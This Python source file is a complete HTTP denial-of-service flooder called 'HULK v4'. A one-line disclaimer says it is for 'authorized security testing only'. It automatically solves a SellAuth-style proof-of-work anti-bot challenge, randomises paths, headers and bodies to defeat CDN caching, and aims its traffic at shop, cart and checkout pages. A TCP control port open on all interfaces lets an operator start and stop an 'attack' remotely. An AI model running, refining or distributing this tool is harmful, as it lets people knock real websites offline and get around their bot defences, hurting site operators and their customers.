#!/usr/bin/env python3
"""
HULK v4 - HTTP stress/flood tool (authorized security testing only).

Standalone asyncio HTTP/1.1 flooder, standard library only.
Features:
  * Built-in solver for the SellAuth-style SHA-1 proof-of-work challenge
    ("Please wait... <3") with automatic cookie refresh.
  * Keep-alive connection pool with full chunked-response support.
  * Randomized paths / methods / headers / bodies to defeat CDN caching.
  * Live statistics (RPS, status histogram, errors).
  * Remote control over TCP: START/STOP/STATUS/QUIT from another machine.

Usage:
  python3 hulk_v4.py --target https://example.com/ --workers 200
  python3 hulk_v4.py --target https://example.com/ --duration 60 --method mixed
  python3 hulk_v4.py --target https://example.com/ --ctrl-port 7777
"""
from __future__ import annotations

import argparse
import asyncio
import hashlib
import json
import os
import random
import re
import ssl
import string
import sys
import time
import urllib.error
import urllib.parse
import urllib.request

CACERT = "/etc/ssl/cert.pem"
BANNER = r"""
 _      _____ ___   ___  __ ___
| |    |  __ \__ \ / _ \/_ |__ \ 
| |    | |__) ) | | | | || |  ) |
| |    |  ___/ / /| | | || | / / 
| |____| |    / /_| |_| || |/ /_ 
|______|_|   |____|\___/ |_|____|
                                 

  HULK v4 - async stress engine
     made by LP2012
"""

MODERN_UAS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:127.0) Gecko/20100101 Firefox/127.0",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.4 Safari/605.1.15",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36 Edg/124.0.0.0",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_5 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.5 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (Linux; Android 14; Pixel 8) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.0.0 Mobile Safari/537.36",
]
REFERRERS = [
    "https://www.google.com/",
    "https://www.google.com/search?q=",
    "https://www.bing.com/search?q=",
    "https://duckduckgo.com/?q=",
    "https://www.facebook.com/",
    "https://www.instagram.com/",
    "https://t.me/",
    "https://www.youtube.com/",
    "",
]
STATIC_PATHS = ["/", "/shop", "/store", "/cart", "/checkout", "/account", "/login",
                "/register", "/search", "/products", "/collections", "/contact",
                "/about", "/api/products", "/api/shop", "/api/v1/shop"]
SLUG_CHARS = string.ascii_lowercase + string.digits


def rand_slug(min_len=4, max_len=12):
    return "".join(random.choices(SLUG_CHARS, k=random.randint(min_len, max_len)))


def make_random_path():
    r = random.random()
    if r < 0.35:
        return "/" + rand_slug()
    if r < 0.55:
        return "/p/" + rand_slug()
    if r < 0.70:
        return "/product/" + rand_slug()
    if r < 0.80:
        return "/products/" + rand_slug() + "?page=" + str(random.randint(1, 50))
    if r < 0.90:
        return "/search?q=" + rand_slug() + "&sort=" + random.choice(["asc", "desc"])
    if r < 0.95:
        return "/api/products/" + rand_slug()
    return random.choice(STATIC_PATHS)


def make_junk(size=1024):
    payload = {}
    for _ in range(random.randint(3, 6)):
        payload[rand_slug(5, 10)] = rand_slug(50, size)
    return json.dumps(payload)


def ssl_ctx():
    return ssl.create_default_context(cafile=CACERT)


def _parse_challenge(body: str):
    """Extract (const, n1, b0, b1) from the PoW challenge JS."""
    m = re.search(r"([0-9A-F]{40})", body)
    if not m:
        return None
    const = m.group(1)
    n1 = int("0x" + const[0], 16)
    m2 = re.search(r"s\[n1\]===0x([0-9a-fA-F]+)&&s\[n1\+0x1\]===0x([0-9a-fA-F]+)", body)
    if not m2:
        return None
    return const, n1, int(m2.group(1), 16), int(m2.group(2), 16)


def solve_pow_sync(target: str, attempts: int = 4) -> str:
    """Fetch the challenge page and solve the SHA-1 proof of work.
    Returns cookie string or None."""
    ua = random.choice(MODERN_UAS)
    req = urllib.request.Request(
        target,
        headers={"User-Agent": ua, "Accept": "text/html,*/*;q=0.8"},
    )
    for attempt in range(attempts):
        try:
            resp = urllib.request.urlopen(req, timeout=25, context=ssl_ctx())
            body = resp.read().decode("utf-8", "replace")
        except urllib.error.HTTPError as e:
            body = e.read().decode("utf-8", "replace")
            if e.code == 429:
                time.sleep(4 + attempt * 3)
                continue
        except (urllib.error.URLError, OSError, ssl.SSLError):
            time.sleep(2)
            continue
        parsed = _parse_challenge(body)
        if not parsed:
            time.sleep(2 + attempt)
            continue
        const, n1, b0, b1 = parsed
        i = 0
        while True:
            d = hashlib.sha1((const + str(i)).encode()).digest()
            if d[n1] == b0 and d[n1 + 1] == b1:
                return f"yX3={const}{i}"
            i += 1
    return None


class Flooder:
    def __init__(self, target: str, workers: int, method: str, stealth: bool = False):
        u = urllib.parse.urlsplit(target)
        self.scheme = u.scheme
        self.host = u.hostname
        self.port = u.port or (443 if u.scheme == "https" else 80)
        self.base = target
        self.workers = workers
        self.method = method
        self.stealth = stealth
        self.cookie = None
        self.running = asyncio.Event()
        self._pool = []
        self._lock = asyncio.Lock()
        self._solving = False
        self.t0 = time.monotonic()
        self.total = 0
        self.errors = 0
        self.dropped = 0
        self.status = {}
        self.window = []
        self.conns_created = 0

    async def _new_conn(self):
        if self.scheme == "https":
            reader, writer = await asyncio.open_connection(
                self.host, self.port, ssl=ssl_ctx(), server_hostname=self.host)
        else:
            reader, writer = await asyncio.open_connection(self.host, self.port)
        self.conns_created += 1
        return reader, writer

    async def _get_conn(self):
        async with self._lock:
            if self._pool:
                return self._pool.pop()
        return await self._new_conn()

    async def _put_conn(self, conn):
        if len(self._pool) < self.workers * 2:
            self._pool.append(conn)
        else:
            conn[1].close()

    def _build(self):
        if self.method == "get":
            method = "GET"
        elif self.method == "post":
            method = "POST"
        else:
            r = random.random()
            if r < 0.55:
                method = "GET"
            elif r < 0.85:
                method = "POST"
            elif r < 0.93:
                method = "HEAD"
            else:
                method = "OPTIONS"
        path = make_random_path()
        if random.random() < 0.3:
            path += ("&" if "?" in path else "?") + "cb=" + rand_slug(8, 14)
        hdrs = {
            "Host": self.host,
            "User-Agent": random.choice(MODERN_UAS),
            "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8",
            "Accept-Language": random.choice(["it-IT,it;q=0.9,en-US;q=0.8,en;q=0.7",
                                               "en-US,en;q=0.9", "it-IT,it;q=0.8"]),
            "Accept-Encoding": "gzip, deflate, br",
            "Cache-Control": "no-cache",
            "Pragma": "no-cache",
            "Connection": "keep-alive",
            "Upgrade-Insecure-Requests": "1",
        }
        ref = random.choice(REFERRERS)
        if ref:
            hdrs["Referer"] = ref
        if self.cookie:
            hdrs["Cookie"] = self.cookie
        body = None
        if method in ("POST", "PUT"):
            body = make_junk(random.randint(256, 1500)).encode()
            hdrs["Content-Type"] = "application/json"
        lines = [f"{method} {path} HTTP/1.1\r\n"]
        for k, v in hdrs.items():
            lines.append(f"{k}: {v}\r\n")
        lines.append("\r\n")
        head = "".join(lines).encode()
        return method, head, body

    async def _read_response(self, reader):
        line = await asyncio.wait_for(reader.readline(), timeout=25)
        if not line:
            return None, False
        parts = line.split(b" ", 2)
        status = int(parts[1]) if len(parts) > 1 and parts[1].isdigit() else 0
        clen = None
        chunked = False
        while True:
            hdr = await asyncio.wait_for(reader.readline(), timeout=25)
            if hdr in (b"\r\n", b"\n", b""):
                break
            low = hdr.lower()
            if low.startswith(b"content-length:"):
                try:
                    clen = int(hdr.split(b":", 1)[1].strip())
                except ValueError:
                    clen = None
            elif low.startswith(b"transfer-encoding:"):
                chunked = b"chunked" in low
        if chunked:
            ok = await self._read_chunked(reader)
            return status, ok
        if clen is None:
            return status, False
        if clen > 65536:
            return status, False
        if clen > 0:
            await asyncio.wait_for(reader.readexactly(clen), timeout=25)
        return status, True

    async def _read_chunked(self, reader, cap=65536):
        total = 0
        while True:
            line = await asyncio.wait_for(reader.readline(), timeout=25)
            if not line:
                return False
            size = int(line.split(b";")[0].strip(), 16)
            if size == 0:
                await asyncio.wait_for(reader.readline(), timeout=25)
                return True
            total += size
            if total > cap:
                return False
            await asyncio.wait_for(reader.readexactly(size), timeout=25)
            await asyncio.wait_for(reader.readline(), timeout=25)

    async def worker(self):
        while self.running.is_set():
            conn = None
            try:
                conn = await self._get_conn()
                _, head, body = self._build()
                writer = conn[1]
                writer.write(head)
                if body:
                    writer.write(body)
                await writer.drain()
                status, keep = await self._read_response(conn[0])
                if status is None:
                    raise ConnectionError("closed")
                self.total += 1
                self.status[status] = self.status.get(status, 0) + 1
                self.window.append(time.monotonic())
                if keep:
                    await self._put_conn(conn)
                    conn = None
                else:
                    self.dropped += 1
                    writer.close()
                    conn = None
                if status == 503 and not self._solving:
                    asyncio.create_task(self._refresh_cookie())
            except asyncio.TimeoutError:
                self.errors += 1
                if conn:
                    conn[1].close()
            except (ConnectionError, ssl.SSLError, OSError, ValueError):
                self.errors += 1
                if conn:
                    conn[1].close()

    async def _refresh_cookie(self):
        self._solving = True
        try:
            ck = await asyncio.to_thread(solve_pow_sync, self.base)
            if ck:
                self.cookie = ck
        finally:
            self._solving = False

    def rps(self):
        now = time.monotonic()
        self.window = [t for t in self.window if now - t <= 5.0]
        return len(self.window) / 5.0

    async def start(self):
        self.cookie = await asyncio.to_thread(solve_pow_sync, self.base)
        if self.cookie:
            print(f"[*] PoW solved -> cookie {self.cookie[:22]}...", flush=True)
        else:
            print("[!] No challenge cookie obtained - flooding without cookie "
                  "(intermittent challenge will still pass sometimes).", flush=True)
        self.running.set()
        self.t0 = time.monotonic()
        for _ in range(self.workers):
            asyncio.create_task(self.worker())

    def stop(self):
        self.running.clear()
        for _, w in self._pool:
            w.close()
        self._pool.clear()

    def stats_line(self):
        uptime = time.monotonic() - self.t0
        hist = ", ".join(f"{k}:{v}" for k, v in sorted(self.status.items()))
        return (f"[{uptime:6.0f}s] req={self.total} rps={self.rps():6.1f} "
                f"conn={self.conns_created} drop={self.dropped} err={self.errors} "
                f"[{hist}]")


class CtlServer:
    def __init__(self, flooder: Flooder):
        self.flooder = flooder

    async def handle(self, reader, writer):
        while True:
            try:
                raw = await asyncio.wait_for(reader.readline(), timeout=600)
            except asyncio.TimeoutError:
                break
            if not raw:
                break
            cmd = raw.decode().strip()
            if cmd.upper().startswith("START"):
                _, _, url = cmd.partition(" ")
                self.flooder.base = url.strip()
                await self.flooder.start()
                writer.write(b"OK started\n")
            elif cmd.upper() == "STOP":
                self.flooder.stop()
                writer.write(b"OK stopped\n")
            elif cmd.upper() == "STATUS":
                writer.write((self.flooder.stats_line() + "\n").encode())
            elif cmd.upper() == "QUIT":
                writer.write(b"OK bye\n")
                await writer.drain()
                self.flooder.stop()
                writer.close()
                os._exit(0)
            await writer.drain()


async def stats_printer(flooder: Flooder):
    while True:
        await asyncio.sleep(5)
        if flooder.running.is_set():
            print(flooder.stats_line(), flush=True)


async def amain(args):
    print(BANNER, flush=True)
    print(f"[*] Target : {args.target}", flush=True)
    print(f"[*] Workers: {args.workers}  Method: {args.method}  "
          f"Duration: {args.duration or 'infinite'}", flush=True)
    flooder = Flooder(args.target, args.workers, args.method, stealth=args.stealth)
    if args.ctrl_port:
        srv = await asyncio.start_server(
            CtlServer(flooder).handle, "0.0.0.0", args.ctrl_port)
        print(f"[*] Control channel on 0.0.0.0:{args.ctrl_port} "
              f"(send STOP from your PC to halt the attack)", flush=True)
    await flooder.start()
    asyncio.create_task(stats_printer(flooder))
    try:
        if args.duration:
            await asyncio.sleep(args.duration)
            flooder.stop()
            print("[*] Duration reached - attack stopped.")
        else:
            await asyncio.Event().wait()
    except KeyboardInterrupt:
        pass
    finally:
        flooder.stop()
        print("[*] Attack stopped. Connections closed.")


def main():
    p = argparse.ArgumentParser(description="HULK v4 async stress engine")
    p.add_argument("--target", required=True, help="Target URL")
    p.add_argument("--workers", type=int, default=150)
    p.add_argument("--duration", type=int, default=0,
                   help="Attack duration in seconds (0 = until STOP/Ctrl+C)")
    p.add_argument("--method", choices=["get", "post", "mixed"], default="mixed")
    p.add_argument("--stealth", action="store_true")
    p.add_argument("--ctrl-port", type=int, default=0, help="Remote control TCP port")
    args = p.parse_args()
    try:
        asyncio.run(amain(args))
    except KeyboardInterrupt:
        print("\n[*] Interrupted.")
    sys.exit(0)


if __name__ == "__main__":
    main()
